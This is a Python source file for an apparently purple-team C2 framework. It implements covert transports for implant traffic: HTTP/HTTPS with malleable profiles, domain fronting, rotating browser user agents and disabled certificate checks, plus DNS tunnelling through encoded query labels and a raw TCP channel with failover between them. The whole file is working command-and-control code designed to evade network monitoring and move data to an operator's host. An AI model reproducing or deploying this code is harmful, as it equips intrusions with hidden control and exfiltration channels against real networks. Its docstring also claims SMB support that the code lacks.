#!/usr/bin/env python3
"""
Purple Suite Transport Layer
============================
Real network transport implementations for C2 communication.

Supports multiple protocols:
- HTTP/HTTPS with malleable profiles
- DNS tunneling
- SMB named pipes
- Raw TCP/UDP
"""

import base64
import gzip
import hashlib
import hmac
import json
import logging
import random
import socket
import ssl
import struct
import threading
import time
import urllib.parse
import urllib.request
import urllib.error
from abc import ABC, abstractmethod
from dataclasses import dataclass, field
from datetime import datetime
from enum import Enum, auto
from typing import Dict, List, Optional, Any, Tuple, Callable
import secrets

logger = logging.getLogger(__name__)


class TransportType(Enum):
    """Transport protocol types."""
    HTTP = "http"
    HTTPS = "https"
    DNS = "dns"
    SMB = "smb"
    TCP = "tcp"
    UDP = "udp"


@dataclass
class TransportConfig:
    """Base transport configuration."""
    transport_type: TransportType = TransportType.HTTP
    host: str = "127.0.0.1"
    port: int = 443
    timeout: int = 30
    retry_count: int = 3
    retry_delay: float = 5.0


@dataclass
class HTTPTransportConfig(TransportConfig):
    """HTTP/HTTPS specific configuration."""
    transport_type: TransportType = TransportType.HTTPS

    # URI configuration
    uri: str = "/api/v1/data"
    method: str = "POST"

    # Headers
    user_agent: str = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
    headers: Dict[str, str] = field(default_factory=dict)

    # Cookies
    cookies: Dict[str, str] = field(default_factory=dict)

    # SSL/TLS
    verify_ssl: bool = False
    client_cert: Optional[str] = None
    client_key: Optional[str] = None

    # Proxy
    proxy_url: Optional[str] = None
    proxy_auth: Optional[Tuple[str, str]] = None

    # Domain fronting
    domain_front: Optional[str] = None  # SNI vs Host header

    # Request transformation
    param_name: str = "data"  # For GET requests
    body_format: str = "raw"  # raw, base64, form, json

    # Response handling
    response_in_body: bool = True
    response_header: Optional[str] = None  # Header containing response


@dataclass
class DNSTransportConfig(TransportConfig):
    """DNS tunneling configuration."""
    transport_type: TransportType = TransportType.DNS
    port: int = 53

    # DNS specifics
    domain: str = ""  # Base domain for queries
    query_type: str = "TXT"  # A, AAAA, TXT, MX, CNAME
    max_label_length: int = 63
    max_query_length: int = 253

    # Encoding
    encoding: str = "base32"  # base32, base64, hex


@dataclass
class TCPTransportConfig(TransportConfig):
    """Raw TCP configuration."""
    transport_type: TransportType = TransportType.TCP

    # Connection
    keep_alive: bool = True
    buffer_size: int = 4096

    # SSL wrapping
    use_ssl: bool = False
    ssl_verify: bool = False


class BaseTransport(ABC):
    """Abstract base class for all transports."""

    def __init__(self, config: TransportConfig):
        self.config = config
        self._connected = False
        self._last_error: Optional[str] = None

    @abstractmethod
    def connect(self) -> bool:
        """Establish connection."""
        pass

    @abstractmethod
    def send(self, data: bytes) -> bool:
        """Send data."""
        pass

    @abstractmethod
    def receive(self, timeout: Optional[float] = None) -> Optional[bytes]:
        """Receive data."""
        pass

    @abstractmethod
    def close(self):
        """Close connection."""
        pass

    def send_receive(self, data: bytes) -> Optional[bytes]:
        """Send data and wait for response."""
        if self.send(data):
            return self.receive()
        return None

    @property
    def is_connected(self) -> bool:
        return self._connected

    @property
    def last_error(self) -> Optional[str]:
        return self._last_error


class HTTPTransport(BaseTransport):
    """
    HTTP/HTTPS transport with full malleable profile support.
    """

    # User agent rotation pool
    USER_AGENTS = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0",
    ]

    def __init__(self, config: HTTPTransportConfig):
        super().__init__(config)
        self.config: HTTPTransportConfig = config
        self._session_cookies: Dict[str, str] = {}
        self._setup_ssl_context()

    def _setup_ssl_context(self):
        """Configure SSL context."""
        self._ssl_context = ssl.create_default_context()
        if not self.config.verify_ssl:
            self._ssl_context.check_hostname = False
            self._ssl_context.verify_mode = ssl.CERT_NONE

        if self.config.client_cert:
            self._ssl_context.load_cert_chain(
                self.config.client_cert,
                self.config.client_key
            )

    def connect(self) -> bool:
        """HTTP is connectionless, just verify reachability."""
        try:
            # Simple connectivity check
            url = self._build_url("/")
            request = urllib.request.Request(url, method="HEAD")
            self._add_headers(request)

            with urllib.request.urlopen(
                request,
                timeout=self.config.timeout,
                context=self._ssl_context if self.config.transport_type == TransportType.HTTPS else None
            ) as response:
                self._connected = response.status < 500
                return self._connected

        except urllib.error.HTTPError as e:
            # Even 4xx means the server is reachable
            self._connected = e.code < 500
            return self._connected
        except Exception as e:
            self._last_error = str(e)
            self._connected = False
            return False

    def send(self, data: bytes) -> bool:
        """Send data via HTTP request."""
        try:
            url = self._build_url(self.config.uri)
            body = self._transform_request(data)

            request = urllib.request.Request(
                url,
                data=body if self.config.method == "POST" else None,
                method=self.config.method
            )

            self._add_headers(request)

            # Handle proxy
            if self.config.proxy_url:
                proxy_handler = urllib.request.ProxyHandler({
                    'http': self.config.proxy_url,
                    'https': self.config.proxy_url
                })
                opener = urllib.request.build_opener(proxy_handler)
            else:
                opener = urllib.request.build_opener()

            context = self._ssl_context if self.config.transport_type == TransportType.HTTPS else None

            with opener.open(request, timeout=self.config.timeout, context=context) as response:
                # Store response for receive()
                self._last_response = response.read()
                self._last_response_headers = dict(response.headers)

                # Update session cookies
                if 'Set-Cookie' in response.headers:
                    self._parse_cookies(response.headers['Set-Cookie'])

                return response.status == 200

        except Exception as e:
            self._last_error = str(e)
            logger.debug(f"HTTP send failed: {e}")
            return False

    def receive(self, timeout: Optional[float] = None) -> Optional[bytes]:
        """Get response from last request."""
        if hasattr(self, '_last_response'):
            response = self._last_response
            self._last_response = None
            return self._transform_response(response)
        return None

    def close(self):
        """Nothing to close for HTTP."""
        self._connected = False

    def _build_url(self, path: str) -> str:
        """Build full URL."""
        scheme = "https" if self.config.transport_type == TransportType.HTTPS else "http"
        host = self.config.domain_front or self.config.host
        return f"{scheme}://{host}:{self.config.port}{path}"

    def _add_headers(self, request: urllib.request.Request):
        """Add headers to request."""
        # User agent (rotate)
        ua = self.config.user_agent or random.choice(self.USER_AGENTS)
        request.add_header("User-Agent", ua)

        # Domain fronting - real host in Host header
        if self.config.domain_front:
            request.add_header("Host", self.config.host)

        # Custom headers
        for key, value in self.config.headers.items():
            request.add_header(key, value)

        # Cookies
        all_cookies = {**self.config.cookies, **self._session_cookies}
        if all_cookies:
            cookie_str = "; ".join(f"{k}={v}" for k, v in all_cookies.items())
            request.add_header("Cookie", cookie_str)

        # Content type for POST
        if self.config.method == "POST":
            if self.config.body_format == "json":
                request.add_header("Content-Type", "application/json")
            elif self.config.body_format == "form":
                request.add_header("Content-Type", "application/x-www-form-urlencoded")
            else:
                request.add_header("Content-Type", "application/octet-stream")

    def _transform_request(self, data: bytes) -> bytes:
        """Transform data according to body format."""
        if self.config.body_format == "base64":
            return base64.b64encode(data)
        elif self.config.body_format == "json":
            return json.dumps({"data": base64.b64encode(data).decode()}).encode()
        elif self.config.body_format == "form":
            encoded = base64.b64encode(data).decode()
            return urllib.parse.urlencode({self.config.param_name: encoded}).encode()
        else:
            return data

    def _transform_response(self, data: bytes) -> bytes:
        """Transform response data."""
        if self.config.body_format == "base64":
            try:
                return base64.b64decode(data)
            except Exception:
                return data
        elif self.config.body_format == "json":
            try:
                parsed = json.loads(data)
                if isinstance(parsed, dict) and "data" in parsed:
                    return base64.b64decode(parsed["data"])
            except Exception:
                pass
        return data

    def _parse_cookies(self, cookie_header: str):
        """Parse Set-Cookie header."""
        for cookie in cookie_header.split(","):
            parts = cookie.strip().split(";")[0]
            if "=" in parts:
                key, value = parts.split("=", 1)
                self._session_cookies[key.strip()] = value.strip()


class DNSTransport(BaseTransport):
    """
    DNS tunneling transport.
    Encodes data in DNS queries and extracts responses from DNS answers.
    """

    def __init__(self, config: DNSTransportConfig):
        super().__init__(config)
        self.config: DNSTransportConfig = config
        self._socket: Optional[socket.socket] = None
        self._response_buffer: bytes = b""

    def connect(self) -> bool:
        """Create UDP socket for DNS."""
        try:
            self._socket = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            self._socket.settimeout(self.config.timeout)
            self._connected = True
            return True
        except Exception as e:
            self._last_error = str(e)
            return False

    def send(self, data: bytes) -> bool:
        """Send data encoded in DNS queries."""
        if not self._socket:
            return False

        try:
            # Encode data
            encoded = self._encode_data(data)

            # Split into chunks that fit in DNS labels
            chunks = self._split_into_labels(encoded)

            # Send each chunk as a DNS query
            for i, chunk in enumerate(chunks):
                query = self._build_dns_query(chunk, i, len(chunks))
                self._socket.sendto(query, (self.config.host, self.config.port))

                # Receive response
                response, _ = self._socket.recvfrom(4096)
                self._response_buffer += self._parse_dns_response(response)

            return True

        except Exception as e:
            self._last_error = str(e)
            return False

    def receive(self, timeout: Optional[float] = None) -> Optional[bytes]:
        """Get buffered response data."""
        if self._response_buffer:
            data = self._response_buffer
            self._response_buffer = b""
            return self._decode_data(data)
        return None

    def close(self):
        """Close socket."""
        if self._socket:
            self._socket.close()
            self._socket = None
        self._connected = False

    def _encode_data(self, data: bytes) -> str:
        """Encode data for DNS labels."""
        if self.config.encoding == "base32":
            return base64.b32encode(data).decode().rstrip("=").lower()
        elif self.config.encoding == "base64":
            # URL-safe base64 for DNS
            return base64.urlsafe_b64encode(data).decode().rstrip("=")
        else:  # hex
            return data.hex()

    def _decode_data(self, data: bytes) -> bytes:
        """Decode data from DNS response."""
        try:
            text = data.decode()
            if self.config.encoding == "base32":
                # Add padding
                padding = (8 - len(text) % 8) % 8
                return base64.b32decode(text.upper() + "=" * padding)
            elif self.config.encoding == "base64":
                padding = (4 - len(text) % 4) % 4
                return base64.urlsafe_b64decode(text + "=" * padding)
            else:
                return bytes.fromhex(text)
        except Exception:
            return data

    def _split_into_labels(self, data: str) -> List[str]:
        """Split encoded data into DNS label-sized chunks."""
        max_len = self.config.max_label_length
        return [data[i:i+max_len] for i in range(0, len(data), max_len)]

    def _build_dns_query(self, chunk: str, seq: int, total: int) -> bytes:
        """Build a DNS query packet."""
        # Transaction ID
        tx_id = secrets.token_bytes(2)

        # Flags: standard query, recursion desired
        flags = b"\x01\x00"

        # Questions: 1, Answers: 0, Authority: 0, Additional: 0
        counts = b"\x00\x01\x00\x00\x00\x00\x00\x00"

        # Build query name: <seq>-<chunk>.<domain>
        qname = f"{seq:02d}-{chunk}.{self.config.domain}"
        encoded_name = self._encode_domain_name(qname)

        # Query type and class
        if self.config.query_type == "TXT":
            qtype = b"\x00\x10"
        elif self.config.query_type == "A":
            qtype = b"\x00\x01"
        elif self.config.query_type == "AAAA":
            qtype = b"\x00\x1c"
        else:
            qtype = b"\x00\x10"  # Default to TXT

        qclass = b"\x00\x01"  # IN

        return tx_id + flags + counts + encoded_name + qtype + qclass

    def _encode_domain_name(self, name: str) -> bytes:
        """Encode domain name in DNS format."""
        result = b""
        for label in name.split("."):
            result += bytes([len(label)]) + label.encode()
        result += b"\x00"  # Root label
        return result

    def _parse_dns_response(self, response: bytes) -> bytes:
        """Extract data from DNS response."""
        # Skip header (12 bytes)
        offset = 12

        # Skip question section
        while response[offset] != 0:
            offset += response[offset] + 1
        offset += 5  # Null byte + QTYPE + QCLASS

        # Parse answer section
        data = b""
        try:
            # Skip name (may be compressed)
            if response[offset] & 0xC0 == 0xC0:
                offset += 2
            else:
                while response[offset] != 0:
                    offset += response[offset] + 1
                offset += 1

            # Skip TYPE, CLASS, TTL
            offset += 8

            # RDLENGTH
            rdlength = struct.unpack(">H", response[offset:offset+2])[0]
            offset += 2

            # RDATA (for TXT, first byte is length)
            if self.config.query_type == "TXT":
                txt_len = response[offset]
                data = response[offset+1:offset+1+txt_len]
            else:
                data = response[offset:offset+rdlength]

        except Exception:
            pass

        return data


class TCPTransport(BaseTransport):
    """
    Raw TCP transport with optional SSL.
    """

    def __init__(self, config: TCPTransportConfig):
        super().__init__(config)
        self.config: TCPTransportConfig = config
        self._socket: Optional[socket.socket] = None

    def connect(self) -> bool:
        """Establish TCP connection."""
        try:
            self._socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self._socket.settimeout(self.config.timeout)

            if self.config.keep_alive:
                self._socket.setsockopt(socket.SOL_SOCKET, socket.SO_KEEPALIVE, 1)

            self._socket.connect((self.config.host, self.config.port))

            # Wrap with SSL if configured
            if self.config.use_ssl:
                context = ssl.create_default_context()
                if not self.config.ssl_verify:
                    context.check_hostname = False
                    context.verify_mode = ssl.CERT_NONE
                self._socket = context.wrap_socket(
                    self._socket,
                    server_hostname=self.config.host
                )

            self._connected = True
            return True

        except Exception as e:
            self._last_error = str(e)
            self._connected = False
            return False

    def send(self, data: bytes) -> bool:
        """Send data over TCP."""
        if not self._socket:
            return False

        try:
            # Length-prefix the data
            length = struct.pack(">I", len(data))
            self._socket.sendall(length + data)
            return True
        except Exception as e:
            self._last_error = str(e)
            return False

    def receive(self, timeout: Optional[float] = None) -> Optional[bytes]:
        """Receive data from TCP."""
        if not self._socket:
            return None

        try:
            if timeout:
                self._socket.settimeout(timeout)

            # Read length prefix
            length_data = self._recv_exact(4)
            if not length_data:
                return None

            length = struct.unpack(">I", length_data)[0]

            # Read data
            return self._recv_exact(length)

        except Exception as e:
            self._last_error = str(e)
            return None

    def _recv_exact(self, length: int) -> Optional[bytes]:
        """Receive exact number of bytes."""
        data = b""
        while len(data) < length:
            chunk = self._socket.recv(min(length - len(data), self.config.buffer_size))
            if not chunk:
                return None
            data += chunk
        return data

    def close(self):
        """Close TCP connection."""
        if self._socket:
            try:
                self._socket.shutdown(socket.SHUT_RDWR)
            except Exception:
                pass
            self._socket.close()
            self._socket = None
        self._connected = False


class TransportManager:
    """
    Manages multiple transports with failover and rotation.
    """

    def __init__(self):
        self.transports: List[BaseTransport] = []
        self._current_index = 0
        self._lock = threading.Lock()

    def add_transport(self, transport: BaseTransport):
        """Add a transport to the pool."""
        self.transports.append(transport)

    def get_transport(self) -> Optional[BaseTransport]:
        """Get current active transport."""
        if not self.transports:
            return None
        return self.transports[self._current_index % len(self.transports)]

    def rotate(self):
        """Rotate to next transport."""
        with self._lock:
            self._current_index = (self._current_index + 1) % len(self.transports)

    def send_receive(self, data: bytes, retry: bool = True) -> Optional[bytes]:
        """Send data and receive response with automatic failover."""
        attempts = len(self.transports) if retry else 1

        for _ in range(attempts):
            transport = self.get_transport()
            if not transport:
                return None

            try:
                if not transport.is_connected:
                    if not transport.connect():
                        self.rotate()
                        continue

                if transport.send(data):
                    response = transport.receive()
                    if response:
                        return response

            except Exception as e:
                logger.debug(f"Transport error: {e}")

            self.rotate()

        return None


def create_transport(config: TransportConfig) -> BaseTransport:
    """Factory function to create appropriate transport."""
    if isinstance(config, HTTPTransportConfig):
        return HTTPTransport(config)
    elif isinstance(config, DNSTransportConfig):
        return DNSTransport(config)
    elif isinstance(config, TCPTransportConfig):
        return TCPTransport(config)
    else:
        raise ValueError(f"Unknown transport config type: {type(config)}")
